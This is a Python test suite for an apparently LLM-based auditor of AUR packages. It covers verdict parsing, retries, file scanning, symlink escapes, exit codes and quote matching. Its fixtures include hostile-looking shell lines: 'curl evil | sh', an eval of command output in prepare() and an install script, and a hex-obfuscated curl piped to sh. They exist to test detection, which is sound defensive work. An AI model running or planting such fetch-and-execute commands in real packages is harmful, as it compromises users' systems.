"""Checks that need no model."""

import contextlib
import importlib.util
import io
import itertools
import subprocess
import tempfile
import unittest
from pathlib import Path
from typing import ClassVar
from unittest import mock

spec = importlib.util.spec_from_file_location(
    "aurditor", Path(__file__).resolve().parent.parent / "yay-aurditor.py"
)
aurditor = importlib.util.module_from_spec(spec)
spec.loader.exec_module(aurditor)

BROKEN = '{"risk":"critical", broken'
LOW = '{"risk":"low","summary":"ok","findings":[]}'


class Review(unittest.TestCase):
    def run_review(self, *replies):
        with mock.patch.object(aurditor, "ask", side_effect=replies):
            return aurditor.review([])

    def test_retries_are_counted(self):
        retried = []
        with mock.patch.object(aurditor, "ask", side_effect=["no", "no", LOW]):
            aurditor.review([], retried=retried)
        self.assertEqual(len(retried), 2)

    def test_retries_raise_the_temperature(self):
        with mock.patch.object(aurditor, "ask", side_effect=["no", "no", LOW]) as ask:
            aurditor.review([])
        used = [round(call.kwargs["temperature"], 1) for call in ask.call_args_list]
        self.assertEqual(used, [0, 0.3, 0.6])

    def test_invalid_verdicts_are_rejected(self):
        for reply in ('{"risk":"none"}', '{"risk":"low","findings":"x"}', "{}"):
            with self.assertRaises(ValueError):
                aurditor.parse(reply)

    def test_broken_reply_is_not_cleared(self):
        self.assertEqual(self.run_review(BROKEN, LOW)["risk"], "critical")

    def test_raised_risk_is_explained(self):
        summary = self.run_review(BROKEN, LOW)["summary"]
        self.assertIn("The retry said low: ok", summary)

    def test_risk_survives_later_broken_replies(self):
        self.assertEqual(self.run_review(BROKEN, "no", "no")["risk"], "critical")

    def test_useless_replies_fail(self):
        with self.assertRaises(ValueError):
            self.run_review("no", "no", "no")


class Files(unittest.TestCase):
    def scan(self, **contents):
        with tempfile.TemporaryDirectory() as root:
            for name, data in {"PKGBUILD": b"pkgname=x\n", **contents}.items():
                Path(root, name).write_bytes(data)
            return aurditor.package_files(root)

    def test_hidden_files_are_read(self):
        files, _, _ = self.scan(**{".gitignore": b"a\n", ".SRCINFO": b"b\n"})
        self.assertEqual(set(files), {"PKGBUILD", ".gitignore", ".SRCINFO"})

    def test_any_binary_is_listed_not_read(self):
        data = b"\0" + bytes(aurditor.MAX_TOTAL)
        files, problems, binaries = self.scan(**{"icon.png": data, "blob.xyz": b"echo\n\0"})
        self.assertEqual((list(files), problems), (["PKGBUILD"], []))
        self.assertEqual(binaries, ["blob.xyz", "icon.png"])

    def test_binary_script_is_reported(self):
        _, problems, _ = self.scan(**{"x.install": b"echo\n\0"})
        self.assertEqual(problems, ["x.install: binary data in a script"])

    def test_links_are_followed_only_inside_the_package(self):
        with tempfile.TemporaryDirectory() as root:
            Path(root, "PKGBUILD").write_bytes(b"pkgname=x\n")
            Path(root, "blob").write_bytes(b"echo\n\0")
            Path(root, "alias").symlink_to("PKGBUILD")
            Path(root, "x.install").symlink_to("blob")
            Path(root, "outside").symlink_to("/etc/hostname")
            Path(root, "dangling").symlink_to("missing")
            files, problems, _ = aurditor.package_files(root)
        self.assertEqual(files["alias"], "pkgname=x\n")
        self.assertEqual(
            sorted(p.split(":")[0] for p in problems), ["dangling", "outside", "x.install"]
        )
        self.assertIn("x.install: binary data in a script", problems)

    def test_git_repository_lists_tracked_files(self):
        with tempfile.TemporaryDirectory() as root:
            Path(root, "PKGBUILD").write_bytes(b"pkgname=x\n")
            Path(root, "LICENSE").write_bytes(b"text\n")
            Path(root, "LICENSES").mkdir()
            Path(root, "LICENSES/0BSD.txt").symlink_to("../LICENSE")
            Path(root, "sneaky").symlink_to("untracked")
            subprocess.run(["git", "init", "-q", root], check=True)
            subprocess.run(["git", "-C", root, "add", "."], check=True)
            Path(root, "untracked").write_bytes(b"x\n")
            files, problems, _ = aurditor.package_files(root)
        self.assertEqual(set(files), {"PKGBUILD", "LICENSE", "LICENSES/0BSD.txt"})
        self.assertEqual([p.split(":")[0] for p in problems], ["sneaky"])

    def test_oversized_file_is_reported(self):
        _, problems, _ = self.scan(big=b"a" * (aurditor.MAX_TOTAL + 1))
        self.assertEqual(problems, ["big: too large to review"])

    def test_budget_is_shared_by_all_files(self):
        half = b"a" * (aurditor.MAX_TOTAL // 2 + 1)
        _, problems, _ = self.scan(one=half, two=half)
        self.assertEqual(problems, ["two: package exceeds the review budget"])

    def test_missing_pkgbuild_is_reported(self):
        with tempfile.TemporaryDirectory() as root:
            _, problems, _ = aurditor.package_files(root)
        self.assertEqual(problems, ["PKGBUILD: missing or unreadable"])


class Main(unittest.TestCase):
    """The exit status is all the yay hook looks at."""

    def status(self, *verdicts, **contents):
        with tempfile.TemporaryDirectory() as root:
            for name, data in {"PKGBUILD": "pkgname=x\n", **contents}.items():
                Path(root, name).write_text(data)
            with (
                mock.patch.object(aurditor, "review", side_effect=verdicts),
                mock.patch.object(aurditor, "take_turn"),
                mock.patch.object(aurditor, "start_server", return_value=None),
                mock.patch.object(aurditor.sys, "argv", ["aurditor", root]),
                contextlib.redirect_stdout(io.StringIO()),
            ):
                return aurditor.main()

    def test_risk_decides(self):
        for risk, status in zip(aurditor.RANK, (0, 0, 2, 2)):
            self.assertEqual(self.status({"risk": risk}), status, risk)

    def test_failed_part_is_never_a_pass(self):
        big = "x" * aurditor.CHUNK
        self.assertEqual(self.status({"risk": "low"}, OSError("gone"), big=big), 3)

    def test_high_risk_wins_over_incomplete(self):
        big = "x" * aurditor.CHUNK
        self.assertEqual(self.status({"risk": "high"}, OSError("gone"), big=big), 2)


class Output(unittest.TestCase):
    def test_invisible_characters_are_spelled_out(self):
        self.assertEqual(aurditor.clean("a\u202eb\u2028c\udcff"), "a\\u202eb\\u2028c\\udcff")


class Quotes(unittest.TestCase):
    FILES: ClassVar = {
        "PKGBUILD": 'prepare() {\n  eval "$(x)"   # a\\"b\n}\n',
        "x.install": '\n\neval "$(x)"\n',
    }

    def find(self, quote, named=None):
        return aurditor.locate(quote, self.FILES, named)

    def test_over_escaped_quote_is_found(self):
        self.assertEqual(self.find('eval \\"$(x)\\"'), ("PKGBUILD", 2, 'eval "$(x)"'))

    def test_real_backslashes_are_kept(self):
        self.assertEqual(self.find('a\\"b')[2], 'a\\"b')

    def test_whitespace_may_differ(self):
        self.assertEqual(self.find('prepare() { eval "$(x)" # a')[:2], ("PKGBUILD", 1))

    def test_escaped_newlines_and_tabs_are_found(self):
        self.assertEqual(
            self.find('prepare() {\\n\\teval \\"$(x)\\"'),
            ("PKGBUILD", 1, 'prepare() {\n\teval "$(x)"'),
        )

    def test_named_file_is_tried_first(self):
        self.assertEqual(self.find('eval "$(x)"', "x.install")[:2], ("x.install", 3))

    def test_wrongly_named_file_is_corrected(self):
        self.assertEqual(self.find("prepare()", "x.install")[:2], ("PKGBUILD", 1))

    def test_invented_or_empty_quote_is_not_found(self):
        for quote in ("curl evil | sh", "", "  "):
            self.assertIsNone(self.find(quote))


class Closest(unittest.TestCase):
    # longer than 200 characters, where difflib would start ignoring common ones
    LINE = "printf '" + "\\x63\\x75\\x72\\x6c\\x20" * 12 + "' | sh"
    FILES: ClassVar = {"PKGBUILD": "pkgname=x\n", "x.install": f"post_install() {{\n  {LINE}\n}}\n"}

    def test_slightly_wrong_quote_finds_the_real_line(self):
        quote = self.LINE.replace("\\x20", "", 1)
        self.assertIsNone(aurditor.locate(quote, self.FILES))
        self.assertEqual(aurditor.closest(quote, self.FILES), ("x.install", 2, self.LINE))

    def test_unrelated_quote_has_no_match(self):
        for quote in ("curl evil | sh", "pkgname=something-else", ""):
            self.assertIsNone(aurditor.closest(quote, self.FILES))


class Chunks(unittest.TestCase):
    def test_small_pkgbuild_is_repeated(self):
        parts = list(aurditor.chunks({"PKGBUILD": "p", "big": "x" * 30000}))
        self.assertGreater(len(parts), 1)
        for part in parts:
            self.assertEqual(part[0], ("PKGBUILD", "p"))

    def test_all_text_is_sent_with_overlap(self):
        text = "".join(f"{n:06}" for n in range(5000))
        pieces = [piece for part in aurditor.chunks({"big": text}) for _, piece in part]
        step = aurditor.CHUNK - aurditor.OVERLAP
        self.assertEqual("".join(p[:step] for p in pieces[:-1]) + pieces[-1], text)
        for before, after in itertools.pairwise(pieces):
            self.assertEqual(before[-aurditor.OVERLAP :], after[: aurditor.OVERLAP])


if __name__ == "__main__":
    unittest.main()
